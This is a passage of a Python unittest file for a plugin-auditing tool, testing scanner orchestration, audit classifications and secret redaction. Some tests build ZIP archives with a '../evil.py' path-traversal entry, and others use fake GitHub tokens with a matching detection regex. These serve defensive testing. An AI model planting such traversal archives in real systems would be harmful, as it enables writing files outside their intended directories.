                                ap.ScannerStatus(name="semgrep", status="skipped"),
                                [],
                            ),
                        ),
                        patch.object(
                            ap,
                            "compare_source_and_artifact_from_snapshot",
                            side_effect=fake_compare,
                        ),
                        patch.object(
                            ap,
                            "check_plugin_json",
                            side_effect=capture_plugin_json,
                        ),
                        patch.object(
                            ap,
                            "check_package_json",
                            side_effect=capture_package_json,
                        ),
                    ):
                        with ExitStack() as materialization_stubs:
                            extract_archive = materialization_stubs.enter_context(
                                patch.object(
                                    ap.audit_source_snapshot,
                                    "_extract_source_archive",
                                    wraps=ap.audit_source_snapshot._extract_source_archive,
                                )
                            )
                            materialization_stubs.enter_context(
                                patch.object(
                                    ap.audit_source_snapshot,
                                    "materialize_source_snapshot",
                                    side_effect=capture_materialize,
                                )
                            )
                            report = ap.audit_repository(
                                "https://github.com/owner/my-plugin",
                                policy=policy,
                                exceptions=[],
                                cache_dir=os.path.join(td, "cache"),
                                skip_cache=True,
                            )

                self.assertEqual(resolve_commit.call_count, 1)
                self.assertEqual(
                    download_calls, [release["assets"][0]["browser_download_url"]]
                )
                self.assertEqual(len(codeload_calls), 1)
                self.assertEqual(codeload_calls[0][0], expected_source_url)
                self.assertEqual(codeload_calls[0][1].get("allow_redirects"), False)
                self.assertEqual(codeload_calls[0][1].get("stream"), True)
                self.assertEqual(
                    codeload_calls[0][1].get("timeout"),
                    (10, 60),
                )
                self.assertEqual(len(extract_archive.call_args_list), 1)
                self.assertEqual(observed["trivy_root"], observed["diff_root"])
                self.assertEqual(observed["diff_ref"], "v1.0.0")
                self.assertIsNotNone(observed["trivy_root"])
                self.assertEqual(len(download_calls), 1)
                snapshot = observed.get("snapshot")
                self.assertIsNotNone(snapshot)
                self.assertIs(snapshot, observed["diff_snapshot"])  # type: ignore[arg-type]
                self.assertEqual(snapshot.source_root, observed["diff_root"])  # type: ignore[attr-defined]
                self.assertEqual(report.final_classification, "PASS")
                self.assertEqual(report.plugin_name, "SourcePlugin")
                self.assertEqual(observed_paths["plugin"], "plugin.json@v1.0.0")
                self.assertEqual(observed_paths["package"], "package.json@v1.0.0")
                self.assertEqual(observed["trivy_root"], observed["diff_root"])

    def _source_preparation_failure_report(
        self,
        *,
        trivy_required: bool,
        source_diff_required: bool,
        trivy_enabled: bool = True,
        source_diff_enabled: bool = True,
        trivy_status: ap.ScannerStatus | None = None,
        trivy_findings: list[ap.Finding] | None = None,
        clamav_status: ap.ScannerStatus | None = None,
        clamav_findings: list[ap.Finding] | None = None,
        semgrep_status: ap.ScannerStatus | None = None,
        semgrep_findings: list[ap.Finding] | None = None,
        zip_data_override: bytes | None = None,
        materialize_failure: str = "source snapshot failed",
        materialize_error: Exception | None = None,
    ) -> tuple[ap.AuditReport, dict[str, int]]:
        zip_data = zip_data_override or _make_zip(
            [
                _regular(
                    "my-plugin/plugin.json",
                    json.dumps({"name": "ZipOnlyPlugin", "flags": []}),
                ),
                _regular(
                    "my-plugin/package.json",
                    json.dumps({"name": "zip-only-package"}),
                ),
                _regular("my-plugin/main.py", "# hello\n"),
            ]
        )
        release = {
            "tag_name": "v1.0.0",
            "assets": [
                {
                    "name": "plugin.zip",
                    "id": 1,
                    "browser_download_url": "https://example.com/my-plugin.zip",
                }
            ],
        }
        meta = {"default_branch": "main", "archived": False}
        policy = ap._default_policy()
        policy["scanners"]["trivy"]["required"] = trivy_required
        policy["scanners"]["trivy"]["enabled"] = trivy_enabled
        policy["scanners"]["source_artifact_diff"]["required"] = source_diff_required
        policy["scanners"]["source_artifact_diff"]["enabled"] = source_diff_enabled

        trivy_status = trivy_status or ap.ScannerStatus(name="trivy", status="passed")
        trivy_findings = trivy_findings or []
        clamav_status = clamav_status or ap.ScannerStatus(
            name="clamav", status="passed"
        )
        clamav_findings = clamav_findings or []
        semgrep_status = semgrep_status or ap.ScannerStatus(
            name="semgrep", status="skipped"
        )
        semgrep_findings = semgrep_findings or []

        counts = {
            "trivy": 0,
            "materialize": 0,
            "compare": 0,
            "clamav": 0,
            "semgrep": 0,
        }

        def fake_download(url, destination, policy=None):
            del url, policy
            Path(destination).write_bytes(zip_data)
            return hashlib.sha256(zip_data).hexdigest()

        def fake_trivy(_artifact_root, _policy, source_root=None):
            counts["trivy"] += 1
            del source_root
            if not _policy["scanners"]["trivy"].get("enabled", True):
                return ap.ScannerStatus(name="trivy", status="skipped"), []
            return trivy_status, trivy_findings

        def fake_materialize(*_args, **_kwargs):
            counts["materialize"] += 1
            raise materialize_error or RuntimeError(materialize_failure)

        def fake_compare(_extract_root, _source_snapshot, _ref):
            counts["compare"] += 1
            return (
                {"ref": "v1.0.0", "checked": False},
                [],
                ap.ScannerStatus(name="source-artifact-diff", status="failed"),
            )

        def fake_clamav(*_args, **_kwargs):
            counts["clamav"] += 1
            del _args, _kwargs
            return clamav_status, clamav_findings

        def fake_semgrep(*_args, **_kwargs):
            counts["semgrep"] += 1
            del _args, _kwargs
            return semgrep_status, semgrep_findings

        with tempfile.TemporaryDirectory() as td:
            with (
                patch.object(ap, "get_repo_metadata", return_value=meta),
                patch.object(ap, "get_releases", return_value=[release]),
                patch.object(ap, "download_zip", side_effect=fake_download),
                patch.object(
                    ap.audit_source_snapshot,
                    "materialize_source_snapshot",
                    side_effect=fake_materialize,
                ),
                patch.object(ap, "run_clamav", side_effect=fake_clamav),
                patch.object(ap, "run_trivy", side_effect=fake_trivy),
                patch.object(ap, "run_semgrep", side_effect=fake_semgrep),
                patch.object(
                    ap,
                    "compare_source_and_artifact_from_snapshot",
                    side_effect=fake_compare,
                ),
            ):
                report = ap.audit_repository(
                    "https://github.com/owner/my-plugin",
                    policy=policy,
                    exceptions=[],
                    cache_dir=os.path.join(td, "cache"),
                    skip_cache=True,
                )

        return report, counts

    def test_source_preparation_failure_with_both_sources_disabled(self):
        source_findings = [
            ap.Finding(
                rule_id="CACHED_FINDING",
                severity="medium",
                classification="PASS_WITH_WARNINGS",
                path="plugin.zip",
                line=1,
                message="artifact scan finding",
                evidence="",
                scanner="trivy",
            )
        ]
        report, counts = self._source_preparation_failure_report(
            trivy_required=False,
            source_diff_required=False,
            trivy_enabled=False,
            source_diff_enabled=False,
            trivy_status=ap.ScannerStatus(name="trivy", status="skipped"),
            trivy_findings=source_findings,
            clamav_status=ap.ScannerStatus(name="clamav", status="passed"),
            clamav_findings=[
                ap.Finding(
                    rule_id="CLAM_FOUND",
                    severity="low",
                    classification="PASS_WITH_WARNINGS",
                    path="plugin/main.py",
                    line=1,
                    message="clamav test",
                    evidence="",
                    scanner="clamav",
                )
            ],
        )
        self.assertEqual(report.final_classification, "PASS_WITH_WARNINGS")
        self.assertEqual(counts["materialize"], 1)
        self.assertEqual(counts["trivy"], 1)
        self.assertEqual(counts["compare"], 0)
        self.assertEqual(report.plugin_name, "ZipOnlyPlugin")
        self.assertTrue(
            any(
                status.name == "trivy" and status.status == "skipped"
                for status in report.scanner_statuses
            )
        )
        self.assertTrue(
            any(
                status.name == "source-artifact-diff" and status.status == "skipped"
                for status in report.scanner_statuses
            )
        )
        self.assertTrue(
            any(
                finding.rule_id == "SOURCE_ARTIFACT_PREPARATION_FAILED"
                for finding in report.findings
            )
        )
        self.assertTrue(any(f.rule_id == "CLAM_FOUND" for f in report.findings))

    def test_source_preparation_failure_marks_required_as_audit_error(self):
        report, counts = self._source_preparation_failure_report(
            trivy_required=True, source_diff_required=True
        )
        self.assertEqual(report.final_classification, "AUDIT_ERROR")
        self.assertEqual(report.identity_status, "CURRENT")
        self.assertEqual(report.completion_status, "incomplete")
        self.assertEqual(counts["materialize"], 1)
        self.assertEqual(counts["trivy"], 1)
        self.assertEqual(counts["compare"], 0)
        self.assertEqual(len(report.errors), 0)
        self.assertEqual(report.plugin_name, "ZipOnlyPlugin")
        self.assertTrue(
            any(
                finding.rule_id == "SOURCE_ARTIFACT_PREPARATION_FAILED"
                for finding in report.findings
            )
        )
        self.assertTrue(
            any(
                status.name == "source-artifact-diff" and status.status == "failed"
                for status in report.scanner_statuses
            )
        )

    def test_source_preparation_failure_marks_trivy_required_as_audit_error(self):
        report, counts = self._source_preparation_failure_report(
            trivy_required=True,
            source_diff_required=False,
            source_diff_enabled=False,
            trivy_status=ap.ScannerStatus(name="trivy", status="passed"),
        )
        self.assertEqual(report.final_classification, "AUDIT_ERROR")
        self.assertEqual(report.identity_status, "CURRENT")
        self.assertEqual(report.completion_status, "incomplete")
        self.assertEqual(counts["materialize"], 1)
        self.assertEqual(counts["trivy"], 1)
        self.assertEqual(counts["compare"], 0)
        self.assertTrue(
            any(
                status.name == "trivy" and status.status == "failed"
                for status in report.scanner_statuses
            )
        )

    def test_oversized_source_is_manual_review_unless_artifact_scan_failed(self):
        too_large = pru.DownloadLimitError("Streamed response exceeds 268435456 bytes")
        report, counts = self._source_preparation_failure_report(
            trivy_required=True,
            source_diff_required=True,
            materialize_error=too_large,
        )
        self.assertEqual(report.final_classification, "MANUAL_REVIEW")
        self.assertEqual(report.completion_status, "completed")
        self.assertEqual(counts["clamav"], 1)
        statuses = {s.name: s.status for s in report.scanner_statuses}
        self.assertEqual(statuses["trivy"], "unsupported")
        self.assertEqual(statuses["source-artifact-diff"], "unsupported")

        report, _counts = self._source_preparation_failure_report(
            trivy_required=True,
            source_diff_required=True,
            trivy_status=ap.ScannerStatus(name="trivy", status="failed"),
            materialize_error=too_large,
        )
        self.assertEqual(report.final_classification, "AUDIT_ERROR")

    def test_source_preparation_failure_marks_source_diff_required_as_audit_error(self):
        report, counts = self._source_preparation_failure_report(
            trivy_required=False,
            source_diff_required=True,
            trivy_enabled=False,
            source_diff_enabled=True,
            trivy_status=ap.ScannerStatus(name="trivy", status="skipped"),
        )
        self.assertEqual(report.final_classification, "AUDIT_ERROR")
        self.assertEqual(report.identity_status, "CURRENT")
        self.assertEqual(report.completion_status, "incomplete")
        self.assertEqual(counts["materialize"], 1)
        self.assertEqual(counts["trivy"], 1)
        self.assertEqual(counts["compare"], 0)
        self.assertTrue(
            any(
                status.name == "source-artifact-diff" and status.status == "failed"
                for status in report.scanner_statuses
            )
        )

    def test_source_preparation_failure_marks_optional_as_pass_with_warnings(self):
        report, counts = self._source_preparation_failure_report(
            trivy_required=False, source_diff_required=False
        )
        self.assertEqual(report.final_classification, "PASS_WITH_WARNINGS")
        self.assertEqual(report.identity_status, "CURRENT")
        self.assertEqual(report.completion_status, "completed")
        self.assertEqual(counts["materialize"], 1)
        self.assertEqual(counts["trivy"], 1)
        self.assertEqual(counts["compare"], 0)
        self.assertEqual(report.plugin_name, "ZipOnlyPlugin")
        self.assertTrue(
            any(
                finding.rule_id == "SOURCE_ARTIFACT_PREPARATION_FAILED"
                for finding in report.findings
            )
        )
        self.assertTrue(
            any(
                status.name == "source-artifact-diff" and status.status == "failed"
                for status in report.scanner_statuses
            )
        )
        self.assertTrue(
            any(
                finding.rule_id == "SOURCE_ARTIFACT_DIFF_INCOMPLETE"
                for finding in report.findings
            )
        )
        self.assertTrue(
            any(
                status.name == "trivy" and status.status == "failed"
                for status in report.scanner_statuses
            )
        )
        self.assertTrue(
            any(
                status.name == "source-artifact-diff" and status.status == "failed"
                for status in report.scanner_statuses
            )
        )

    def test_source_preparation_failure_preserves_scanner_findings_and_bounds_secrets(
        self,
    ):
        long_secret = 'token="aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"'
        report, _ = self._source_preparation_failure_report(
            trivy_required=False,
            source_diff_required=False,
            materialize_failure=f"failed: {long_secret}",
            trivy_findings=[
                ap.Finding(
                    rule_id="TRIVY_FINDING",
                    severity="low",
                    classification="PASS_WITH_WARNINGS",
                    path="artifact:plugin/main.py",
                    line=1,
                    message="artifact-only trivy detail",
                    evidence="",
                    scanner="trivy",
                )
            ],
            trivy_status=ap.ScannerStatus(
                name="trivy", status="failed", detail=f"failed: {long_secret}"
            ),
            clamav_findings=[
                ap.Finding(
                    rule_id="CLAMAV_FINDING",
                    severity="low",
                    classification="PASS_WITH_WARNINGS",
                    path="artifact:plugin/main.py",
                    line=2,
                    message="clamav finding",
                    evidence="",
                    scanner="clamav",
                )
            ],
            semgrep_findings=[
                ap.Finding(
                    rule_id="SEMIGREP_FINDING",
                    severity="low",
                    classification="PASS_WITH_WARNINGS",
                    path="artifact:plugin/main.py",
                    line=3,
                    message="semgrep finding",
                    evidence="",
                    scanner="semgrep",
                )
            ],
        )
        trivy_status = next(
            (status for status in report.scanner_statuses if status.name == "trivy"),
            None,
        )
        self.assertIsNotNone(trivy_status)
        self.assertIsNotNone(trivy_status.detail)
        self.assertIn("source snapshot preparation failed", trivy_status.detail or "")
        self.assertNotIn("aaaaaaaa", trivy_status.detail or "")
        self.assertTrue(
            any(finding.rule_id == "TRIVY_FINDING" for finding in report.findings)
        )
        self.assertTrue(
            any(finding.rule_id == "CLAMAV_FINDING" for finding in report.findings)
        )
        self.assertTrue(
            any(finding.rule_id == "SEMIGREP_FINDING" for finding in report.findings)
        )

    def test_source_preparation_failure_preserves_trivy_and_source_context_with_bound(
        self,
    ):
        token_start = 248
        long_secret = "ghp_" + "a" * 36
        prefix = "source snapshot materialization failed while reading tag payload "
        prefix_padding = "x" * (token_start - len(prefix))
        token_end = token_start + len(long_secret) - 1
        long_exception_detail = (
            prefix + prefix_padding + long_secret + ("x" * 300) + ("secret-tail " * 10)
        )
        self.assertEqual(len(prefix_padding), token_start - len(prefix))
        self.assertEqual(long_exception_detail.index(long_secret), token_start)
        self.assertEqual(token_end, token_start + len(long_secret) - 1)
        self.assertEqual(
            long_exception_detail.index(long_secret) + len(long_secret) - 1, token_end
        )
        self.assertLess(token_start, ap.EVIDENCE_MAX_LEN)
        self.assertGreater(token_end, ap.EVIDENCE_MAX_LEN)
        self.assertGreater(len(long_exception_detail), ap.EVIDENCE_MAX_LEN)
        long_artifact_detail = (
            "artifact-trivy-non-secret-marker="
            + ("x" * 420)
            + "|nonsecret-context=true"
        )
        report, counts = self._source_preparation_failure_report(
            trivy_required=False,
            source_diff_required=False,
            trivy_enabled=True,
            source_diff_enabled=True,
            materialize_failure=long_exception_detail,
            trivy_status=ap.ScannerStatus(
                name="trivy",
                status="failed",
                detail=long_artifact_detail,
            ),
            trivy_findings=[
                ap.Finding(
                    rule_id="TRIVY_FINDING",
                    severity="low",
                    classification="PASS_WITH_WARNINGS",
                    path="artifact:plugin/main.py",
                    line=1,
                    message="artifact-only trivy finding",
                    evidence="",
                    scanner="trivy",
                )
            ],
            clamav_findings=[
                ap.Finding(
                    rule_id="CLAMAV_FINDING",
                    severity="low",
                    classification="PASS_WITH_WARNINGS",
                    path="artifact:plugin/main.py",
                    line=2,
                    message="clamav finding",
                    evidence="",
                    scanner="clamav",
                )
            ],
            semgrep_findings=[
                ap.Finding(
                    rule_id="SEMIGREP_FINDING",
                    severity="low",
                    classification="PASS_WITH_WARNINGS",
                    path="artifact:plugin/main.py",
                    line=3,
                    message="semgrep finding",
                    evidence="",
                    scanner="semgrep",
                )
            ],
        )

        trivy_status = next(
            (status for status in report.scanner_statuses if status.name == "trivy"),
            None,
        )
        self.assertIsNotNone(trivy_status)
        self.assertIsNotNone(trivy_status.detail)
        self.assertIn("artifact-trivy-non-secret-marker", trivy_status.detail or "")
        self.assertIn("source snapshot preparation failed", trivy_status.detail or "")
        self.assertLessEqual(len(trivy_status.detail or ""), ap.EVIDENCE_MAX_LEN)
        self.assertNotIn("aaaaaaaa", trivy_status.detail or "")
        self.assertNotIn(long_secret, trivy_status.detail or "")
        self.assertNotRegex(trivy_status.detail or "", r"ghp_[A-Za-z0-9]{20,}")

        source_diff_status = next(
            (
                status
                for status in report.scanner_statuses
                if status.name == "source-artifact-diff"
            ),
            None,
        )
        self.assertIsNotNone(source_diff_status)
        self.assertIsNotNone(source_diff_status.detail)
        self.assertLessEqual(len(source_diff_status.detail or ""), ap.EVIDENCE_MAX_LEN)
        self.assertNotIn("aaaaaaaa", source_diff_status.detail or "")
        self.assertIn(
            "source snapshot preparation failed", source_diff_status.detail or ""
        )
        self.assertNotIn("ghp_", source_diff_status.detail or "")
        self.assertNotIn("aaaa", source_diff_status.detail or "")
        self.assertNotIn(long_secret, source_diff_status.detail or "")
        self.assertNotRegex(source_diff_status.detail or "", r"ghp_[A-Za-z0-9]{20,}")

        relevant_findings = [
            finding
            for finding in report.findings
            if finding.rule_id
            in {"SOURCE_ARTIFACT_PREPARATION_FAILED", "SOURCE_ARTIFACT_DIFF_INCOMPLETE"}
        ]
        self.assertTrue(
            any(
                f.rule_id == "SOURCE_ARTIFACT_PREPARATION_FAILED"
                for f in relevant_findings
            )
        )
        self.assertTrue(
            any(
                f.rule_id == "SOURCE_ARTIFACT_DIFF_INCOMPLETE"
                for f in relevant_findings
            )
        )
        for finding in relevant_findings:
            self.assertLessEqual(len(finding.evidence), ap.EVIDENCE_MAX_LEN)
            self.assertLessEqual(len(finding.message), ap.EVIDENCE_MAX_LEN)
            self.assertNotIn("ghp_", finding.evidence)
            self.assertNotIn(long_secret, finding.evidence)
            self.assertNotIn("ghp_", finding.message)
            self.assertNotIn(long_secret, finding.message)

        source_preparation_finding = next(
            f
            for f in relevant_findings
            if f.rule_id == "SOURCE_ARTIFACT_PREPARATION_FAILED"
        )
        self.assertIn(
            "Source snapshot could not be prepared from tag commit.",
            source_preparation_finding.message,
        )

        source_diff_incomplete_finding = next(
            f
            for f in relevant_findings
            if f.rule_id == "SOURCE_ARTIFACT_DIFF_INCOMPLETE"
        )
        self.assertIn(
            "source snapshot preparation failed",
            source_diff_incomplete_finding.message,
        )
        self.assertNotIn("ghp_", source_diff_incomplete_finding.message)
        self.assertNotIn(long_secret, source_diff_incomplete_finding.message)
        self.assertNotRegex(
            source_diff_incomplete_finding.message, r"ghp_[A-Za-z0-9]{20,}"
        )

        self.assertNotIn("ghp_", trivy_status.detail or "")
        self.assertNotIn(long_secret, trivy_status.detail or "")
        self.assertIn("source snapshot preparation failed", trivy_status.detail or "")

        self.assertTrue(
            any(finding.rule_id == "TRIVY_FINDING" for finding in report.findings)
        )
        self.assertTrue(
            any(finding.rule_id == "CLAMAV_FINDING" for finding in report.findings)
        )
        self.assertTrue(
            any(finding.rule_id == "SEMIGREP_FINDING" for finding in report.findings)
        )
        self.assertEqual(counts["trivy"], 1)
        self.assertEqual(counts["clamav"], 1)
        self.assertEqual(counts["semgrep"], 1)

    def test_source_preparation_failure_with_blocking_archive_findings_remains_block(
        self,
    ):
        bad_zip_data = _make_zip(
            [
                _regular("../evil.py", "print('nope')"),
                _regular(
                    "my-plugin/plugin.json",
                    json.dumps({"name": "ZipOnlyPlugin", "flags": []}),
                ),
            ]
        )
        report, _ = self._source_preparation_failure_report(
            trivy_required=False,
            source_diff_required=False,
            zip_data_override=bad_zip_data,
        )
        self.assertEqual(report.final_classification, "BLOCK")
        self.assertTrue(any(f.rule_id == "ARCHIVE_TRAVERSAL" for f in report.findings))
        self.assertTrue(
            any(
                finding.rule_id == "SOURCE_ARTIFACT_PREPARATION_FAILED"
                for finding in report.findings
            )
        )

    def test_scanner_precision_fixture_keeps_only_intended_survivors(self):
        report = self._run_scanner_precision_fixture()
        rule_ids = [finding.rule_id for finding in report.findings]
        self.assertEqual(
            rule_ids,
            [
                "SENSITIVE_ENV_HARVEST",
                "EXEC_SUBPROCESS_RUN",
                "SECRET_GITHUB_TOKEN",
            ],
        )
        self.assertNotIn("PRIVILEGE_MOUNT", rule_ids)
        self.assertNotIn("MODIFIED_SOURCE_FILE", rule_ids)
        env_finding = next(
            finding
            for finding in report.findings
            if finding.rule_id == "SENSITIVE_ENV_HARVEST"
        )
        self.assertEqual(env_finding.classification, "PASS_WITH_WARNINGS")
        secret_finding = next(
            finding
            for finding in report.findings
            if finding.rule_id == "SECRET_GITHUB_TOKEN"
        )
        self.assertEqual(secret_finding.classification, "MANUAL_REVIEW")
        self.assertEqual(report.final_classification, "MANUAL_REVIEW")
        self.assertEqual(report.plugin_name, "Syncthing")
        self.assertEqual(
            report.archive_stats.static_scan_skipped_extensions,
            {".json": 2, ".map": 1},
        )

    def test_generated_json_skip_does_not_bypass_metadata_checks(self):
        report = self._run_scanner_precision_fixture(plugin_flags=["root"])
        self.assertIn("ROOT_ACCESS", {finding.rule_id for finding in report.findings})

    def test_clean_plugin_passes(self):
        zip_data = self._make_simple_zip()

        meta = {
            "default_branch": "main",
            "archived": False,
            "description": "A test plugin",
        }
        release = {
            "tag_name": "v1.0.0",
            "prerelease": False,
            "assets": [
                {
                    "name": "my-plugin.zip",
                    "id": 1,
                    "browser_download_url": "https://example.com/my-plugin.zip",
                }
            ],
        }

        _ok_clamav = (ap.ScannerStatus(name="clamav", status="passed"), [])
        _ok_trivy = (ap.ScannerStatus(name="trivy", status="passed"), [])

        # We need a real temp file for inspect_zip; write the ZIP there
        with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as tf:
            tf.write(zip_data)
            tf_path = tf.name
        try:
            import hashlib

            def fake_download(url, dest_path, policy=None):
                del url, policy
                Path(dest_path).write_bytes(zip_data)
                sha = hashlib.sha256(zip_data).hexdigest()
                return sha

            source_snapshot = self._build_source_snapshot(
                plugin_json=b'{"name":"MyPlugin","flags":[]}',
                package_json=b'{"name":"my-plugin"}',
                commit_sha="commit123",
                repository="https://github.com/owner/my-plugin",
            )

            with (
                patch.object(ap, "get_repo_metadata", return_value=meta),
                patch.object(ap, "get_releases", return_value=[release]),
                patch.object(ap, "download_zip", side_effect=fake_download),
                patch.object(
                    ap.audit_source_snapshot,
                    "materialize_source_snapshot",
                    return_value=source_snapshot,
                ),
                patch.object(ap, "run_clamav", return_value=_ok_clamav),
                patch.object(ap, "run_trivy", return_value=_ok_trivy) as mocked_trivy,
                patch.object(
                    ap,
                    "run_semgrep",
                    return_value=(
                        ap.ScannerStatus(name="semgrep", status="skipped"),
                        [],
                    ),
                ),
                patch.object(
                    ap,
                    "compare_source_and_artifact_from_snapshot",
                    return_value=(
                        {"ref": "v1.0.0", "checked": True},
                        [],
                        ap.ScannerStatus(name="source-artifact-diff", status="passed"),
                    ),
                ),
            ):
                report = ap.audit_repository(
                    "https://github.com/owner/my-plugin",
                    policy=ap._default_policy(),
                    exceptions=[],
                    cache_dir="/tmp/test-audit-cache",
                    skip_cache=True,
                )
            self.assertNotEqual(report.final_classification, "AUDIT_ERROR")
            self.assertEqual(report.plugin_name, "MyPlugin")
            self.assertEqual(
                mocked_trivy.call_args.kwargs["source_root"],
                source_snapshot.source_root,
            )
        finally:
            os.unlink(tf_path)

    def test_policy_demotes_audited_finding_without_dropping_it(self):
        zip_data = _make_zip(
            [
                _regular(
                    "my-plugin/plugin.json",
                    json.dumps({"name": "MyPlugin", "flags": []}),
                ),
                _regular(
                    "my-plugin/main.py",
                    'import subprocess\nsubprocess.run(["sudo", "true"])\n',
                ),
            ]
        )
        release = {
            "tag_name": "v1.0.0",
            "assets": [
                {
                    "name": "my-plugin.zip",
                    "id": 1,
                    "browser_download_url": "https://example.com/my-plugin.zip",
                }
            ],
        }

        def fake_download(_url, dest_path, policy=None):
            del policy
            Path(dest_path).write_bytes(zip_data)
            return hashlib.sha256(zip_data).hexdigest()

        source_snapshot = self._build_source_snapshot(
            plugin_json=b'{"name": "MyPlugin", "flags": []}',
            package_json=b'{"name": "my-plugin", "private": true}',
            commit_sha="commit123",
            repository="https://github.com/owner/my-plugin",
        )

        passed = ap.ScannerStatus(name="fixture", status="passed")
        with (
            patch.object(
                ap,
                "get_repo_metadata",
                return_value={"default_branch": "main", "archived": False},
            ),
            patch.object(ap, "get_releases", return_value=[release]),
            patch.object(ap, "download_zip", side_effect=fake_download),
            patch.object(
                ap.audit_source_snapshot,
                "materialize_source_snapshot",
                return_value=source_snapshot,
            ),
            patch.object(ap, "run_clamav", return_value=(passed, [])),
            patch.object(ap, "run_trivy", return_value=(passed, [])),
            patch.object(ap, "run_semgrep", return_value=(passed, [])),
            patch.object(
                ap,
                "compare_source_and_artifact_from_snapshot",
                return_value=(
                    {},
                    [],
                    ap.ScannerStatus(name="source-artifact-diff", status="passed"),
                ),
            ),
        ):
            policy = ap._default_policy()
            policy["rule_classifications"] = {"PRIVILEGE_SUDO": "PASS_WITH_WARNINGS"}
            report = ap.audit_repository(
                "https://github.com/owner/my-plugin",
                policy=policy,
                exceptions=[],
                skip_cache=True,
            )

        sudo_finding = next(
            finding
            for finding in report.findings
            if finding.rule_id == "PRIVILEGE_SUDO"
        )
        self.assertEqual(sudo_finding.classification, "PASS_WITH_WARNINGS")
        self.assertEqual(report.final_classification, "PASS_WITH_WARNINGS")
        self.assertIn(
            "PRIVILEGE_SUDO", ap._rationale_rule_ids(report, "PASS_WITH_WARNINGS")
        )

    def test_archive_traversal_blocks(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("../evil.py", "bad")
        zip_data = buf.getvalue()

        meta = {"default_branch": "main", "archived": False}
        release = {
            "tag_name": "v1.0.0",
            "prerelease": False,
            "assets": [
                {
                    "name": "plugin.zip",
                    "id": 1,
                    "browser_download_url": "https://example.com/plugin.zip",
                }
            ],
        }

        def fake_download(url, dest_path, policy=None):
            del url, policy
            Path(dest_path).write_bytes(zip_data)
            import hashlib

            return hashlib.sha256(zip_data).hexdigest()

        # Archive is unsafe so scanners are never called; pass empty statuses.
        with (
            patch.object(ap, "get_repo_metadata", return_value=meta),
            patch.object(ap, "get_releases", return_value=[release]),
            patch.object(ap, "download_zip", side_effect=fake_download),
        ):
            # Disable required scanners so BLOCK is not masked by AUDIT_ERROR.
            policy = ap._default_policy()
            policy["scanners"]["clamav"]["required"] = False
            policy["scanners"]["trivy"]["required"] = False
            policy["scanners"]["source_artifact_diff"]["required"] = False
            report = ap.audit_repository(
                "https://github.com/owner/evil-plugin",
                policy=policy,
                exceptions=[],
                skip_cache=True,
            )
        self.assertEqual(report.final_classification, "BLOCK")
        rule_ids = {f.rule_id for f in report.findings}
        self.assertIn("ARCHIVE_TRAVERSAL", rule_ids)

    def test_missing_repository_returns_audit_error(self):
        import requests as req

        mock_resp = MagicMock()
        mock_resp.status_code = 404
        err = req.HTTPError(response=mock_resp)
        with patch.object(ap, "get_repo_metadata", side_effect=err):
            report = ap.audit_repository(
                "https://github.com/owner/nonexistent",
                policy=ap._default_policy(),
                exceptions=[],
                skip_cache=True,
            )
        self.assertEqual(report.final_classification, "AUDIT_ERROR")

    def test_no_releases_returns_audit_error(self):
        meta = {"default_branch": "main", "archived": False}
        with (
            patch.object(ap, "get_repo_metadata", return_value=meta),
            patch.object(ap, "get_releases", return_value=[]),
        ):
            report = ap.audit_repository(
                "https://github.com/owner/no-releases",
                policy=ap._default_policy(),
                exceptions=[],
                skip_cache=True,
            )
        self.assertEqual(report.final_classification, "AUDIT_ERROR")

    def test_metadata_prefers_release_tag_not_default_branch(self):
        zip_data = self._make_zip_with_metadata(
            plugin_name="ZipPlugin", package_name="zip-package"
        )
        meta = {"default_branch": "main", "archived": False}
        release = {
            "tag_name": "v1.0.0",
            "prerelease": False,
            "assets": [
                {
                    "name": "plugin.zip",
                    "id": 1,
                    "browser_download_url": "https://example.com/plugin.zip",
                }
            ],
        }

        def fake_download(url, dest_path, policy=None):
            del url, policy
            Path(dest_path).write_bytes(zip_data)
            import hashlib

            return hashlib.sha256(zip_data).hexdigest()

        source_snapshot = self._build_source_snapshot(
            plugin_json=json.dumps({"name": "TaggedPlugin", "flags": []}).encode(),
            package_json=json.dumps({"name": "tagged-package"}).encode(),
            repository="https://github.com/owner/my-plugin",
        )

        with (
            patch.object(ap, "get_repo_metadata", return_value=meta),
            patch.object(ap, "get_releases", return_value=[release]),
            patch.object(ap, "download_zip", side_effect=fake_download),
            patch.object(
                ap.audit_source_snapshot,
                "materialize_source_snapshot",
                return_value=source_snapshot,
            ),
            patch.object(
                ap,
                "run_clamav",
                return_value=(ap.ScannerStatus(name="clamav", status="passed"), []),
            ),
            patch.object(
                ap,
                "run_trivy",
                return_value=(ap.ScannerStatus(name="trivy", status="passed"), []),
            ),
            patch.object(
                ap,
                "run_semgrep",
                return_value=(ap.ScannerStatus(name="semgrep", status="skipped"), []),
            ),
            patch.object(
                ap,
                "compare_source_and_artifact_from_snapshot",
                return_value=(
                    {"ref": "v1.0.0", "checked": True},
                    [],
                    ap.ScannerStatus(name="source-artifact-diff", status="passed"),
                ),
            ),
        ):
            report = ap.audit_repository(
                "https://github.com/owner/my-plugin",
                policy=ap._default_policy(),
                exceptions=[],
                skip_cache=True,
            )
        self.assertEqual(report.plugin_name, "TaggedPlugin")

    def test_zip_metadata_used_when_tag_metadata_absent(self):
        zip_data = self._make_zip_with_metadata(
            plugin_name="ZipOnlyPlugin", package_name="zip-only-pkg"
        )
        meta = {"default_branch": "main", "archived": False}
        release = {
            "tag_name": "v1.0.0",
            "prerelease": False,
            "assets": [
                {
                    "name": "plugin.zip",
                    "id": 1,
                    "browser_download_url": "https://example.com/plugin.zip",
                }
            ],
        }

        def fake_download(url, dest_path, policy=None):
            del url, policy
            Path(dest_path).write_bytes(zip_data)
            import hashlib

            return hashlib.sha256(zip_data).hexdigest()

        with (
            patch.object(ap, "get_repo_metadata", return_value=meta),
            patch.object(ap, "get_releases", return_value=[release]),
            patch.object(ap, "download_zip", side_effect=fake_download),
            patch.object(
                ap.audit_source_snapshot,
                "materialize_source_snapshot",
                return_value=self._build_source_snapshot(
                    plugin_json=None,
                    package_json=None,
                    commit_sha="commit123",
                    repository="https://github.com/owner/my-plugin",
                ),
            ),
            patch.object(
                ap,
                "run_clamav",
                return_value=(ap.ScannerStatus(name="clamav", status="passed"), []),
            ),
            patch.object(
                ap,
                "run_trivy",
                return_value=(ap.ScannerStatus(name="trivy", status="passed"), []),
            ),
            patch.object(
                ap,
                "run_semgrep",
